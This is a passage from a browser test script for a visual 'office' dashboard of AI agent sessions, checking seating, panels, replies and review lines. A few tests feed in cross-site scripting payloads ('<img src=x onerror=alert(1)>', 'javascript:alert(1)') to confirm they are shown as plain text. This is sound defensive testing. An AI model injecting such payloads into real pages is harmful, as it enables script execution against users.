  check('the card draws the screen', await run(`document.querySelector('#screen').getContext('2d').getImageData(20, 20, 1, 1).data[3] > 0`))
  await run(`document.querySelector('#list [data-id=p6]').click(); __step(60); document.querySelector('#screen').width = 640; __step(30)`)
  check('an unchanging screen is redrawn after its canvas is reset', await run(`document.querySelector('#screen').getContext('2d').getImageData(20, 20, 1, 1).data[3] > 0`))
  await press('Escape'); check('Escape closes the card', await run(`document.querySelector('#card').hidden`)); await run('__step(120)')
  const you = () => run(`document.querySelector('.tag.you').style.transform`), before = await you()
  await send('Input.dispatchKeyEvent', { type: 'keyDown', key: 'a' }); await run('__step(20)'); await send('Input.dispatchKeyEvent', { type: 'keyUp', key: 'a' }); await run('__step(20)')
  check('WASD moves you', before !== await you())
  for (const [count, label] of [[24, 'the office grows'], [3, 'people go home'], [0, 'the office empties'], [12, 'people come back']]) { await feed(count); await run('__step(900)'); check(`${label}: ${count} name tags`, await run(`document.querySelectorAll('button.tag').length`) === count) }
  // Idle people are taken off the reading for a while and come back with the same id
  const away = (...ids) => { const data = office(12); data.people = data.people.filter(p => !ids.includes(p.id)); data.left = ids.length; return post(data) }
  const at = i => run(`[...document.querySelectorAll('button.tag')].find(t => t.firstChild.textContent === 'Worker ${i}')?.style.transform || ''`), tags = () => run(`document.querySelectorAll('button.tag').length`)
  await run(`document.querySelector('#list [data-id=p4]').click(); __step(60)`); const seat = await at(4)
  await away('p4'); await run('__step(15)'); const walking = await at(4)
  check('someone leaving stays in sight and walks', !!walking && walking !== seat)
  check('their open card closes', await run(`document.querySelector('#card').hidden`))
  await feed(12); await run('__step(900)'); check('back while still walking out: one of them, still here', await tags() === 12 && !!await at(4))
  await away('p4'); await run('__step(900)'); check('and once through the door they are gone', await tags() === 11 && !await at(4))
  await feed(12); await run('__step(5)'); const arriving = await at(4); await run('__step(900)')
  check('coming back later they walk in', !!arriving && arriving !== await at(4) && await tags() === 12)
  const idle = office(12).people.filter(p => p.status === 'idle' || p.status === 'done').map(p => p.id)
  for (let i = 0; i < 12; i++) { await away(...(i % 2 ? idle : ['p0', 'p1', 'p9', idle[i % idle.length]])); await run(`__step(${7 + i * 13})`); await feed(12); await run(`__step(${5 + i * 7})`) }
  // The desk is kept while they are away, whoever arrives meanwhile
  const everyone = office(12); for (const p of everyone.people) Object.assign(p, { status: 'working', blocker: null }); everyone.needs = []
  const without = (...ids) => ({ ...everyone, people: everyone.people.filter(p => !ids.includes(p.id)), home: ids.map(id => ({ id, name: id, task: '', agentId: '', at: everyone.now, last: '' })) })
  await post(everyone); await run('__step(1500)'); const mine = await at(2)
  // p3 is gone for good, so a newcomer has one free desk, and must not be given the kept one
  const stranger = { ...everyone.people[1], id: 'new', name: 'Worker new' }, both = without('p2'); both.people = both.people.filter(p => p.id !== 'p3')
  await post(both); await run('__step(900)'); await post({ ...both, people: [...both.people, stranger] }); await run('__step(900)')
  await post({ ...everyone, people: [...everyone.people.filter(p => p.id !== 'p3'), stranger] }); await run('__step(1500)')
  // Name tags move up to clear each other, so a desk is told by the column and roughly the row
  const [x, y] = mine.match(/[\d.]+/g).map(Number), [nx, ny] = (await at(2)).match(/[\d.]+/g).map(Number)
  check('back from home to the same desk', Math.abs(nx - x) < 2 && Math.abs(ny - y) < 40)
  // p3 left for good and comes back to find the desk taken, together with somebody new
  const spots = () => run(`[...document.querySelectorAll('button.tag:not(.you):not(.nabil)')].map(t => t.style.transform.match(/[\\d.]+/g).map(Number))`)
  const isApart = all => all.every(([x, y], i) => all.slice(i + 1).every(([u, v]) => Math.abs(x - u) > 2 || Math.abs(y - v) > 40))
  const rest = everyone.people.filter(p => p.id !== 'p3')
  await post(everyone); await run('__step(1500)'); await post({ ...everyone, people: rest }); await run('__step(900)')
  await post({ ...everyone, people: [...rest, stranger] }); await run('__step(900)')
  await post({ ...everyone, people: [{ ...stranger, id: 'newer', name: 'Worker newer' }, ...rest, stranger, everyone.people[3]] }); await run('__step(1500)')
  const seats = await spots()
  check('nobody shares a desk after comings and goings', seats.length === 14 && isApart(seats))
  await feed(12); await run('__step(900)')
  const busy = office(12); for (const p of busy.people) Object.assign(p, { status: 'working', blocker: null }); busy.needs = []; await post(busy); await run('__step(1500)')
  const desks = await run(`[...document.querySelectorAll('button.tag:not(.you):not(.nabil)')].map(t => t.style.transform)`)
  check('after much coming and going everyone has their own desk', desks.length === 12 && new Set(desks).size === 12)
  await feed(12); await run('__step(900)')
  // Leads with and without teams: who gets a glass room, and what happens to it while its lead is away
  const spec = [['Ada', 4], ['Ben', 0], ['Cy', 2]]
  let plan = [], chairs = new Map()
  const assign = (teams, away = []) => { const data = sessions(teams, away); ({ plan, chairs } = seatPeople(plan, new Map([...chairs].filter(([id]) => data.people.some(p => p.id === id))), data.people, data.sessions.map(s => s.id))) }
  const where = id => { const c = chairs.get(id); return `${plan.indexOf(c.row)}.${c.col}` }, rooms = () => plan.filter(r => r.isRoom).map(r => r.lead).join()
  assign(spec); check('a lead with a team gets a room, a lone chat does not', rooms() === 'Ada,Cy' && where('Ada') === '0.0' && !chairs.get('Ben').row.isRoom && new Set([...chairs.keys()].map(where)).size === 9)
  const mates = () => ['Ada1', 'Ada2', 'Ada3', 'Ada4', 'Cy', 'Cy1', 'Ben'].map(where).join(), placed = mates()
  assign(spec, ['Ada']); check('a lead going home moves nobody else', rooms() === 'Ada,Cy' && mates() === placed)
  assign(spec); check('and gets the same room back', where('Ada') === '0.0' && mates() === placed)
  assign(spec, ['Ada', 'Ada1', 'Ada2', 'Ada3', 'Ada4']); check('the room stands while nobody needs it', rooms() === 'Ada,Cy')
  assign([['Ada', 4], ['Ben', 1], ['Cy', 2]], ['Ada', 'Ada1', 'Ada2', 'Ada3', 'Ada4']); check('a new team takes it before the office grows', rooms() === 'Ben,Cy' && where('Ben') === '0.0')
  plan = []; chairs = new Map(); assign([['Ada', 0]]); check('a chat alone in the office has a room', rooms() === 'Ada')
  // The same on the screen
  const names = () => run(`[...document.querySelectorAll('button.tag')].map(t => t.firstChild.textContent).sort().join()`)
  await post(sessions(spec)); await run('__step(900)')
  check('three sessions are all at their desks', (await names()).split(',').length === 9 && await run(`new Set([...document.querySelectorAll('button.tag:not(.you):not(.nabil)')].map(t => t.style.transform)).size`) === 9)
  const near = (a, b) => { const [p, q] = [a, b].map(t => t.match(/[\d.]+/g)?.map(Number)); return !!p && !!q && Math.abs(p[0] - q[0]) < 2 && Math.abs(p[1] - q[1]) < 2 }
  const tag = () => run(`[...document.querySelectorAll('button.tag')].find(t => t.firstChild.textContent === 'Ada lead')?.style.transform || ''`), home = await tag()
  await run(`document.querySelector('#list [data-id=Ada]').click(); __step(60)`); check('clicking a lead opens their card', await run(`document.querySelector('#card h2').textContent === 'Ada lead'`))
  await post(sessions(spec, ['Ada'])); await run('__step(12)'); check('a lead leaving walks out', !!await tag() && await tag() !== home && await run(`document.querySelector('#card').hidden`))
  await run('__step(900)'); check('and is gone, with the team still there', !await tag() && (await names()).split(',').length === 8)
  await run(`document.querySelector('#fit').click(); __step(90)`); await post(sessions(spec)); await run('__step(900)'); await run(`document.querySelector('#fit').click(); __step(90)`)
  check('and walks back to the same desk', near(await tag(), home))
  // Into a lead's room: Nabil with the coffee, then you with a cup, both through the door and never the glass
  await visit('file://' + await hooked() + '#virtual'); await run('__step(2)')
  const onlyLead = sessions(spec); for (const p of onlyLead.people) p.status = p.id === 'Ada' ? 'working' : 'idle'
  await post(onlyLead)
  // Steps in small ticks and notes every time the walker passes from one side of a room's walls to the other
  await run(`window.__follow = (who, done) => {
    const { office } = __office, inside = (r, p) => p.x > r.x0 && p.x < r.x1 && p.z > r.z0 && p.z < r.z1, crossings = []
    let last = who.pos.clone()
    for (let i = 0; i < 1500 && !done(); i++) {
      __step(1); const now = who.pos
      for (const r of office.room.rooms) if (inside(r, last) !== inside(r, now)) crossings.push(Math.abs(now.z - r.z1) < .3 && now.x > r.door[0] && now.x < r.door[1])
      last = now.clone()
    }
    return { isDone: done(), crossings }
  }`)
  const byDoor = trip => trip.isDone && trip.crossings.length > 0 && trip.crossings.every(Boolean)
  const coffee = await run(`__follow(__office.nabil.body, () => __office.nabil.cups.has('Ada'))`)
  check('Nabil brings a lead coffee through the door of their room', byDoor(coffee))
  const leadTag = `[...document.querySelectorAll('button.tag')].find(t => t.firstChild.textContent === 'Ada lead')`
  await run(`(() => { const { player, workers } = __office, lead = workers.get('Ada'); player.carry('cup'); player.pos.set(lead.desk.seat.x - 1.5, 0, lead.desk.seat.z) })()`)
  await press('e'); check('nothing is handed over through the glass', await run(`__office.player.carrying === 'cup'`))
  await run(`(() => { const { player, office } = __office; player.pos.copy(office.room.home); ${leadTag}.click() })()`)
  const handed = await run(`__follow(__office.player, () => __office.player.carrying !== 'cup')`)
  check('a coffee is handed over at the lead\'s desk, going in by the door', byDoor(handed) && await run(`document.querySelector('#score').textContent === '☕ 1 delivered'`))
  await open('#virtual'); await run('__step(2)')
  await feed(12); await run('__step(900)')
  const hide = hidden => run(`Object.defineProperty(document, 'hidden', { configurable: true, get: () => ${hidden} }); document.dispatchEvent(new Event('visibilitychange'))`)
  await hide(true); await run('__n.draws = 0; __step(30)'); check('nothing is drawn while hidden', await run('__n.draws') === 0)
  await hide(false); await run('__step(30)'); check('drawing resumes when shown', await run('__n.draws') > 0)
  // Arrivals and departures must free what they put on the graphics card
  const round = async () => { await feed(12); await run('__step(900)'); await feed(0); await run('__step(900)') }
  await round(); const held = await run('__n.live')
  for (let i = 0; i < 3; i++) await round()
  const left = await run('__n.live'); check(`people leaving free their buffers (${held} then ${left})`, left <= held)
  // Ten seconds of an office where everyone stands and waits takes fewer than 30 frames a second
  const still = office(12); for (const p of still.people) Object.assign(p, { status: 'waiting', blocker: null })
  await open('#virtual'); await run('__step(2)'); await post(still); await run('__step(900)')
  const frames = await run('(() => { let n = 0; for (let i = 0; i < 600; i++) { const d = __n.draws; __step(1, 1000 / 60); n += __n.draws > d } return n })()')
  check(`a calm office draws less often (${frames} frames in 10 s)`, frames > 0 && frames < 280)
  await send('Emulation.setEmulatedMedia', { features: [{ name: 'prefers-reduced-motion', value: 'reduce' }] })
  await open('#virtual'); await run('__step(2)'); await feed(12); await run('__n.draws = 0; __step(90)'); check('reduced motion draws, but seldom', await run('__n.draws') > 0)
} else if (mode === 'panel') {
  const check = (label, ok) => { console.log((ok ? 'ok    ' : 'FAIL  ') + label); if (!ok) errors.push(label) }
  if (process.env.ONLY) for (const one of process.env.ONLY.split(',')) await { client: checkClient, decide: checkDecide, stopped: checkStopped, away: checkAway, blind: checkBlind, reader: checkReader, progress: checkProgress, choices: checkChoices, recall: checkRecall, spend: checkSpend, list: checkList, review: checkReview, proof: checkProofReasons, resume: checkResume, tuning: checkTuning, shows: checkShows, update: checkUpdate, elsewhere: checkAskedElsewhere }[one](check)
  else {
  checkIcon(check); await checkClient(check)
  const press = async key => { await send('Input.dispatchKeyEvent', { type: 'keyDown', key }); await run('__step(3)'); await send('Input.dispatchKeyEvent', { type: 'keyUp', key }) }
  const on = () => run(`document.querySelector('#tabs [aria-selected=true]')?.dataset.tab || 'closed'`)
  await open('#virtual'); await run('__step(2)')
  // In the bench the page is its own parent, so its requests can be read back
  await recordRequests()
  await feed(12); await run('__step(300)')
  const sent = async () => { await delivered(); return run(`__sent.splice(0).join(' ')`) }
  const click = sel => run(`document.querySelector(${JSON.stringify(sel)}).click(); __step(10)`)
  check('Needs you is the first tab', await on() === 'needs')
  await click('#items .item:nth-child(2)'); check('a need asks to open its chat', (await sent()) === '{"open":"agent-4"}')
  await click('#items .item:nth-child(1) .go'); check('a need with no chat shows the desk instead', (await sent()) === '' && !(await run(`document.querySelector('#card').hidden`)) && await run(`document.querySelector('#card .chat').hidden`))
  await press('Escape'); check('Esc closes the card first', await run(`document.querySelector('#card').hidden`) && await on() === 'needs')
  await press('Escape'); check('Esc then closes the panel', await on() === 'closed')
  await checkWork(check); await checkProgress(check); await checkChoices(check); await checkRecall(check); await checkSpend(check); await checkTuning(check); await checkFold(check, { click, sent, press }); await open('#virtual'); await run('__step(2)'); await recordRequests(); await feed(12); await run('__step(300)'); await press('Escape')
  await press('p'); check('P opens pull requests', await on() === 'prs')
  await click('#items button.item'); check('a pull request asks for its GitHub page', (await sent()) === '{"url":"https://github.com/demo/demo/pull/102"}')
  await press('t'); check('T opens the team', await on() === 'team' && await run(`document.querySelectorAll('#list > button').length`) === 12)
  await press('n'); const first = await run(`document.activeElement.dataset.person`); await press('n'); check('N steps through the needs', first === 'p3' && await run(`document.activeElement.dataset.person`) === 'p4')
  await feed(12); await run('__step(5)'); check('a new reading keeps the keyboard focus', await run(`document.activeElement.dataset.person`) === 'p4')
  await click('#tabs [data-tab=today]'); check('Today asks for the summary', (await sent()).includes('"summary":true'))
  await post({ report: { text: '<img src=x onerror=alert(1)>' } }); check('summary text is shown as text', await run(`document.querySelector('#items pre').textContent.startsWith('<img') && !document.querySelector('#items img')`))
  const bad = office(12); bad.needs[0].text = '<img src=x>'; bad.prs[0].url = 'javascript:alert(1)'; bad.canOpen = false
  await post(bad); await run('__step(5)'); await click('#tabs [data-tab=needs]')
  check('session text is never markup', await run(`!document.querySelector('#items img') && document.querySelector('#items .what').textContent === '<img src=x>'`))
  check('without navigation no chat is offered', await run(`![...document.querySelectorAll('#items .go')].some(g => g.textContent === 'Open chat')`))
  await click('#tabs [data-tab=prs]'); check('only GitHub links are clickable', await run(`document.querySelectorAll('#items button.item').length`) === 6)
  // A new need brings Nabil over to where you stand
  const more = office(12); more.needs.push({ ...more.needs[0], id: 'new', person: 'p1' }); await post(more)
  let told = false; for (let i = 0; i < 80 && !told; i++) { await run('__step(10, 100)'); told = await run(`document.querySelector('.tag.nabil small').textContent === 'Someone needs you' && !document.querySelector('.tag.nabil small').hidden`) }
  check('Nabil comes to tell you about a new need', told)
  await run('__step(80, 100)'); check('and then goes back to his rounds', await run(`document.querySelector('.tag.nabil small').hidden`))
  // Other chats sit apart, never look for a desk and never bring Nabil over
  await click('#tabs [data-tab=needs]'); await post(office(12)); await run('__step(10)')
  const others = () => run(`document.querySelectorAll('#items .item.other').length`)
  check('more than three other chats start collapsed', await others() === 0 && await run(`document.querySelector('.group span').textContent`) === '5')
  check('the main count is the watched teams only', await run(`document.querySelector('#tabs [data-tab=needs] span').textContent`) === '4')
  await click('.group'); await sent()
  check('other chats open, with a button only where a chat exists', await others() === 5 && await run(`document.querySelectorAll('#items button.item.other, #items .item.other .go').length`) === 1)
  await click('#items .item.other'); check('a row with no chat does nothing', (await sent()) === '' && await run(`document.querySelector('#card').hidden`))
  await click('#items .item.other .go'); check('a row with a chat opens it', (await sent()) === '{"open":"agent-other"}')
  const extra = office(12); extra.needs.push({ ...extra.needs.at(-1), id: 'o9' }); await post(extra); let came = false
  for (let i = 0; i < 30 && !came; i++) { await run('__step(10, 100)'); came = await run(`!document.querySelector('.tag.nabil small').hidden`) }
  check('a new question from another chat does not bring Nabil', !came)
  // Answering from the panel
  const openTab = async name => { if (await on() !== name) await click(`#tabs [data-tab=${name}]`) }
  const tapOn = sel => run(`document.querySelector(${JSON.stringify(sel)}).dispatchEvent(new MouseEvent('click', { detail: 1, bubbles: true })); __step(1)`)
  const fresh = () => post(office(12)), text = sel => run(`document.querySelector(${JSON.stringify(sel)})?.textContent || ''`), isOn = sel => run(`!!document.querySelector(${JSON.stringify(sel)}) && !document.querySelector(${JSON.stringify(sel)}).disabled`)
  const answered = async (key, status) => { await post({ answered: { key, status } }); await run('__step(3)') }
  const type = async chars => { for (const ch of chars) { await send('Input.dispatchKeyEvent', { type: 'keyDown', key: ch, text: ch }); await send('Input.dispatchKeyEvent', { type: 'keyUp', key: ch }) } await run('__step(3)') }
  await fresh(); await run('__step(10)'); await openTab('needs'); await sent()
  const option = '[data-id=n3] .opts button:nth-child(2)'
  await click(option); await run(`document.querySelector(${JSON.stringify(option)})?.click()`)
  check('an option is sent once', (await sent()) === '{"answer":{"id":"n3","option":1}}' && !(await isOn(option)) && await text('[data-id=n3] .state') === 'Sending…')
  for (const [status, words] of [['sent', 'Sent'], ['gone', 'Already answered'], ['refused', 'Open the chat to answer']]) { await answered('need:n3', status); check(`the row says ${words}`, await text('[data-id=n3] .state') === words && !(await isOn(option))) }
  await answered('need:n3', 'failed'); check('a failed send can be tried again', await isOn(option))
  const box = '[data-id=n7] input', you = () => run(`document.querySelector('.tag.you').style.transform`)
  await run(`document.querySelector('${box}').focus()`); const stood = await you(); await type('ntpwasd'); await run('__step(30)')
  check('typing in the reply box does not move or switch tabs', await on() === 'needs' && await you() === stood && await run(`document.querySelector('${box}').value`) === 'ntpwasd' && await run(`document.activeElement.tagName`) === 'INPUT')
  const moved = office(12); moved.needs[1].text = 'Plan ready: a new one'; await post(moved); await run('__step(5)')
  check('a new reading keeps the words and the cursor', await run(`document.activeElement.value`) === 'ntpwasd' && await run(`document.activeElement.selectionStart`) === 7)
  await press('Escape'); check('Escape leaves the box and keeps the panel', await run(`document.activeElement.tagName !== 'INPUT'`) && await on() === 'needs')
  await sent(); await click('[data-id=n7] .reply button'); await run(`document.querySelector('[data-id=n7] .reply button').click()`)
  check('a reply is sent once', (await sent()) === '{"answer":{"id":"n7","text":"ntpwasd"}}' && !(await isOn(box)))
  await answered('need:n7', 'busy'); check('a busy agent says so and can be asked again', await isOn(box) && await text('[data-id=n7] .state') === 'It is working. Try again when it stops')
  await sent()
  const enter = (extra = {}) => run(`document.querySelector('${box}').dispatchEvent(new KeyboardEvent('keydown', { key: 'Enter', bubbles: true, ...${JSON.stringify(extra)} }))`)
  await enter({ isComposing: true }); await enter({ repeat: true }); check('Enter while composing or held sends nothing', (await sent()) === '')
  await run(`document.querySelector('${box}').focus()`); await send('Input.dispatchKeyEvent', { type: 'keyDown', key: 'Enter', windowsVirtualKeyCode: 13, text: '\r' }); await run('__step(3)')
  check('Enter sends the reply', (await sent()) === '{"answer":{"id":"n7","text":"ntpwasd"}}')
  await fresh(); await run('__step(10)')
  check('an answerable row shows everything in full', await run(`getComputedStyle(document.querySelector('[data-id=n3] .what')).webkitLineClamp === 'none' && getComputedStyle(document.querySelector('[data-id=n3] .ctx')).webkitLineClamp === 'none' && document.querySelector('[data-id=n3] .opts small').textContent === 'Users see no change'`))
  check('choices that cannot be picked are only words', await run(`!document.querySelector('[data-id=n4] .opts') && !document.querySelector('[data-id=n4] input')`))
  if (!await run(`!!document.querySelector('[data-id=o0]')`)) await click('.group')
  check('only real buttons look like buttons', await run(`document.querySelector('[data-id=o0] .choices').textContent === 'Choices: Yes · No' && !document.querySelector('[data-id=o0] button') && !!document.querySelector('[data-id=o1] input')`))
  // What Codex's last review said, on the lead's card only
  const checkCodexLine = async check => {
    const now = office(12).now, line = () => run(`(() => { const e = document.querySelector('#card .review'); return e.hidden ? '' : e.textContent || '(empty)' })()`)
    const reviewed = review => { const d = office(12); d.people[0].review = review && { round: 1, count: 0, reason: '', isEdited: false, at: now - 4 * 60000, ...review }; return d }
    const say = async (review, words) => { await post(reviewed(review)); await run('__step(5)'); const got = await line(); check(`the card says "${words}" (${got})`, got === words) }
    await post(office(12)); await run('__step(5)'); await click('#list [data-id=p0]')
    check('the made-up lead has an approved review', await line() === 'Codex approved in round 2 · 4m ago')
    await say({ state: 'asked' }, 'Codex review, round 1: no answer yet · 4m')
    await say({ state: 'approved', round: 2, at: now }, 'Codex approved in round 2 · just now')
    await say({ state: 'approved', isEdited: true }, 'Edited since Codex approved')
    await say({ state: 'changes', count: 3 }, 'Codex asked for 3 changes in round 1')
    await say({ state: 'changes', count: 1, round: 2 }, 'Codex asked for 1 change in round 2')
    await say({ state: 'changes' }, 'Codex asked for changes in round 1')
    await say({ state: 'unclear' }, 'Codex answered without a clear verdict')
    for (const [reason, why] of [['off', 'it is turned off'], ['no-git', 'not a git repository'], ['not-installed', 'Codex is not installed'], ['not-signed-in', 'Codex is not signed in'], ['no-tokens', 'no tokens left'], ['model-refused', 'the model was refused'], ['too-long', 'it took too long'], ['failed', 'it failed']]) await say({ state: 'skipped', reason }, 'No Codex review: ' + why)
    await say({ state: 'skipped', reason: 'no-tokens', round: 2 }, 'No Codex review: no tokens left, round 2')
    await say({ state: 'skipped' }, 'No Codex review')
    await say(null, '')
    // Read against the card behind it, as WCAG counts contrast
    const contrast = () => run(`(() => { const light = e => getComputedStyle(e)[e.id ? 'backgroundColor' : 'color'].match(/\\d+/g).slice(0, 3).map(v => v / 255).map(v => v <= .04045 ? v / 12.92 : ((v + .055) / 1.055) ** 2.4).reduce((n, v, i) => n + v * [.2126, .7152, .0722][i], 0); return (light(document.querySelector('#card')) + .05) / (light(document.querySelector('#card .review')) + .05) })()`)
    for (const review of [{ state: 'approved' }, { state: 'changes', count: 3 }, { state: 'asked' }]) { await post(reviewed(review)); await run('__step(5)'); const n = await contrast(); check(`the ${review.state} line is readable (${n.toFixed(1)}:1)`, n >= 4.5) }
    await send('Emulation.setDeviceMetricsOverride', { width: 400, height: 800, deviceScaleFactor: 2, mobile: false })
    await post(reviewed({ state: 'skipped', reason: 'model-refused', round: 2 })); await run('__step(5)')
    check('the review line does not scroll sideways at 400px', await run(`(() => { const c = document.querySelector('#card'), r = c.querySelector('.review').getBoundingClientRect(); return r.width > 0 && r.right <= c.getBoundingClientRect().right && c.scrollWidth <= c.clientWidth && document.documentElement.scrollWidth <= 400 })()`))
    await send('Emulation.setDeviceMetricsOverride', { width: 1400, height: 900, deviceScaleFactor: 2, mobile: false })
    const gone = reviewed({ state: 'approved' }); gone.home = [{ id: 'gone', name: 'Lead', task: 'Old task', agentId: '', at: now, last: 'Ran the tests', place: null }]
    await post(gone); await run('__step(5)'); await run(`document.querySelector('#list [data-id=gone]').click(); __step(5)`)
    check('somebody who went home without a review shows none', await line() === '')
    gone.home[0].review = { state: 'approved', round: 1, count: 0, reason: '', isEdited: false, at: now - 4 * 60000 }; await post(gone); await run('__step(5)')
    check('and a lead who went home keeps the last answer', await line() === 'Codex approved in round 1 · 4m ago')
    await click('#card .close'); await post(office(12)); await run('__step(5)')
  }
  // Proof, files and chat size
  await fresh(); await run('__step(10)'); await openTab('team')
  const inList = id => text(`#list [data-id=${id}] small`)
  check('the team list says what the log shows', await inList('p0') === 'Checked 3m ago' && await inList('p1') === 'Edited since the last check' && await inList('p2') === 'No check seen' && await inList('p4') === 'Check failed' && await run(`document.querySelector('#list [data-id=p3] small').hidden`))
  const sign = i => run(`(() => { const t = [...document.querySelectorAll('button.tag')].find(t => t.firstChild.textContent === 'Worker ${i}'); return t.children[1].hidden || t.dataset.blocker === 'work' ? '' : t.children[1].textContent })()`)
  const failing = office(12); Object.assign(failing.people[9], { blocker: null, proof: { state: 'failed', command: 'npm test', checkedAt: 1, editedAt: 1 } }); await post(failing); await run('__step(5)')
  check('a failed check signs only somebody who stopped', await sign(6) === 'Check failed' && await sign(9) === '' && await sign(1) === '')
  await click('#list [data-id=p0]'); check('the card lists the files and folds the rest', await text('#card .files h3') === '24 files changed' && await run(`document.querySelectorAll('#card .files > ul li').length === 5 && !document.querySelector('#card details').open && document.querySelectorAll('#card details li').length === 15`) && await text('#card details summary') === '19 more')
  await run(`document.querySelector('#card details').open = true`); await post(office(12)); await run('__step(5)'); check('the folded files stay open', await run(`document.querySelector('#card details').open`))
  check('the card shows proof and chat size', await text('#card .proof span') === 'Checked 3m ago' && await run(`document.querySelector('#card .check').hidden && document.querySelector('#card .context').textContent === '9.4M tokens used, 62% by 7 helpers · holds 310k now'`))
  await click('#card .close'); await click('#list [data-id=p1]'); await sent()
  check('compaction is counted', await text('#card .context') === 'Holds 310k tokens now, compacted once')
  await click('#card .check'); await run(`document.querySelector('#card .check').click()`); check('a check is asked for once', (await sent()) === '{"askCheck":"p1"}' && !(await isOn('#card .check')))
  await answered('check:p1', 'refused'); check('a refused ask says so', await text('#card .check') === 'Open the chat to ask')
  const later = office(12); later.people[1].proof.editedAt += 1000; await post(later); await run('__step(5)'); check('a later edit can be asked about again', await isOn('#card .check'))
  await click('#card .close')
  await checkCodexLine(check)
  // One person with two needs is one person waiting, and an unknown proof is a quiet line with a way to ask
  const unsure = office(12), twice = unsure.needs[0]
  unsure.needs.push({ ...twice, id: twice.id + ':again' }); Object.assign(unsure.people[9], { blocker: null, canAskCheck: true, proof: { state: 'unknown', command: '', checkedAt: 0, editedAt: 1 } })
  await post(unsure); await run('__step(5)'); await openTab('team')
  check('somebody with two needs is counted once', await text('#chips [data-status=waiting]') === `${new Set(unsure.needs.filter(n => !n.isOther).map(n => n.person)).size} need you`)
  await click('#list [data-id=p9]'); check('an unknown check says so, can be asked about and signs nobody', await text('#card .proof span') === "Can't tell if this was checked" && await isOn('#card .check') && await sign(9) === '')
  await click('#card .close')
  // A chat the settings leave out is alive, and the panel says so
  await post({ ...office(12), selected: 'kept-out', isHidden: true, people: [], needs: [], warnings: [] }); await run('__step(600)'); await openTab('needs')
  check('a hidden chat is not called ended', await text('#items .empty') === 'This chat is hidden. Choose Everyone at the top left for the other chats.' && await run(`document.querySelector('#title').textContent === 'This chat is hidden' && document.querySelector('#pick').value === 'kept-out'`))
  await post({ ...office(12), selected: 'gone-now', people: [], needs: [], warnings: [] }); await run('__step(600)')
  check('an ended session stays picked in the picker', await run(`document.querySelector('#pick').selectedOptions[0]?.textContent`) === 'Ended session')
  await fresh(); await run('__step(10)')
  // Tags stay out of the Tab key's way, and the card takes the focus and gives it back
  check('the controls come before the name tags', await run(`!!(document.querySelector('#side').compareDocumentPosition(document.querySelector('#tags')) & Node.DOCUMENT_POSITION_FOLLOWING)`))
  await openTab('team'); await run(`document.querySelector('#list [data-id=p0]').focus(); document.activeElement.click(); __step(5)`)
  const inCard = await run(`document.activeElement === document.querySelector('#card .close')`); await press('Escape')
  check('the card takes the focus and gives it back', inCard && await run(`document.activeElement.dataset.id`) === 'p0')
  const bare = { id: 'bare', name: 'Lead · Fable 5', task: 'Old work', agentId: '', at: office(12).now - 600000, last: 'Ran the tests' }
  await post({ ...office(12), left: 1, home: [bare] }); await run('__step(5)')
  check('a home row with no chat offers the details instead', await run(`!document.querySelector('#list [data-id=bare]').disabled && document.querySelector('#list [data-id=bare] small').textContent === 'Show details'`))
  await sent(); await click('#list [data-id=bare]')
  check('and opens a card without a desk', (await sent()) === '' && await text('#card h2') === 'Lead · Fable 5' && await text('#card em') === 'Went home' && await text('#card .doing') === 'Ran the tests' && await run(`!document.querySelector('#card').hidden && getComputedStyle(document.querySelector('#screen')).display === 'none' && document.querySelector('#card .chat').hidden && document.querySelector('#card .files').hidden`))
  await click('#card .close'); await openTab('needs')
  await sent(); await run(`const s = document.querySelector('#pick'); s.value = 's'; s.dispatchEvent(new Event('change'))`)
  check('a pick in the session list is shown and kept', (await sent()) === '{"session":"s"} {"remember":{"session":"s"}}')
  // Show at desk for somebody the view does not hold asks for everyone, then opens the card
  const elsewhere = () => { const d = office(12); d.selected = 's'; d.people = d.people.filter(p => p.id !== 'p3'); return d }
  await post(elsewhere()); await run('__step(10)'); await sent(); await click('[data-id=n3] .go, button[data-id=n3]')
  check('a need outside the view asks for everyone, keeping nothing', (await sent()) === '{"session":"all"}' && await run(`document.querySelector('#card').hidden`))
  await post(elsewhere()); check('and waits for that reading', await run(`document.querySelector('#card').hidden`))
  await post(office(12)); await run('__step(10)')
  check('then the card opens', await run(`!document.querySelector('#card').hidden`) && await text('#card h2') === 'Worker 3')
  await click('#card .close'); await post(elsewhere()); await run('__step(10)'); await click('[data-id=n3] .go, button[data-id=n3]'); await click('#tabs [data-tab=needs]'); await post(office(12)); await run('__step(10)')
  check('another click forgets the wait', await run(`document.querySelector('#card').hidden`))
  await openTab('needs'); await post({ ...office(12), left: 1, people: office(12).people.filter(p => p.id !== 'p3'), home: [{ ...bare, id: 'p3' }] }); await run('__step(10)')
  check('somebody at home is offered as details, not a desk', await text('[data-id=n3] .go') === 'Show details')
  await click('[data-id=n3] .go, button[data-id=n3]'); check('and the card opens', await text('#card h2') === 'Lead · Fable 5')
  await click('#card .close'); const nobody = office(12); nobody.people = nobody.people.filter(p => p.id !== 'p3'); await post(nobody); await run('__step(10)'); await click('[data-id=n3] .go, button[data-id=n3]')
  check('somebody who is gone is said to be', await text('#note') === 'Not in the office any more' && await run(`document.querySelector('#card').hidden`))
  const job = office(12); Object.assign(job.needs[1], { kind: 'background', agentId: '', context: 'claude attach 7f3a' }); await post(job); await run('__step(10)')
  check('a background job has no desk to show', await run(`!document.querySelector('[data-id=n4] .go') && document.querySelector('[data-id=n4]').tagName !== 'BUTTON'`))
  // On a small window the tags stay out from under the header
  const size = (width, height) => send('Emulation.setDeviceMetricsOverride', { width, height, deviceScaleFactor: 1, mobile: false })
  await size(700, 450); await fresh(); await run('dispatchEvent(new Event("resize")); document.querySelector("#fit").click(); __step(300)')
  const under = await run(`(() => { const h = document.querySelector('#head').getBoundingClientRect(); return [...document.querySelectorAll('button.tag')].filter(t => { const r = t.getBoundingClientRect(); return t.style.visibility !== 'hidden' && r.left < h.right - 1 && r.top < h.bottom - 1 }).length })()`)
  check(`no name tag is under the header on a small window (${under})`, under === 0)
  await size(1400, 900); await run('dispatchEvent(new Event("resize")); document.querySelector("#fit").click(); __step(300)')
  await fresh(); await run('__step(10)'); await openTab('team')
  const covered = () => run(`(() => { const panels = [...document.querySelectorAll('#side, #card')].map(e => e.getBoundingClientRect()).filter(r => r.width); return [...document.querySelectorAll('.tag')].filter(t => { const a = t.getBoundingClientRect(); return t.style.visibility !== 'hidden' && panels.some(r => a.right > r.left + 1 && a.left < r.right - 1 && a.bottom > r.top + 1 && a.top < r.bottom - 1) }).length })()`)
  for (const [width, height] of [[1280, 800], [700, 600], [400, 800]]) {
